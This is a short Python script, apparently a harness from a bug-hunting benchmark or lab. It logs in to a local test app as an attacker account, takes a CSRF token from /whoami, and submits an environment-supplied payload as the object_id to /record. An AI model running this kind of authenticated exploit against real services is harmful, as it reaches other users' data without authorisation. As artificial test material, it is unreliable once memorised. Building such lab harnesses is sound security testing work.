import http.client
import os
from http.cookies import SimpleCookie
from urllib.parse import urlencode

payload = os.environ["BUGHUNTER_PAYLOAD"]
username = os.environ["BUGHUNTER_ATTACKER_USERNAME"]
password = os.environ["BUGHUNTER_ATTACKER_PASSWORD"]
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("POST", "/login", body=urlencode({"username": username, "password": password}), headers={"Content-Type": "application/x-www-form-urlencoded"})
login = connection.getresponse()
login.read()
jar = SimpleCookie(login.getheader("Set-Cookie"))
sid = jar["sid"].value
connection.request("GET", "/whoami", headers={"Cookie": "sid=" + sid})
identity = connection.getresponse()
lines = identity.read().decode("utf-8").splitlines()
csrf = lines[1]
body = urlencode({"object_id": payload, "csrf": csrf})
connection.request("POST", "/record", body=body, headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "sid=" + sid})
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
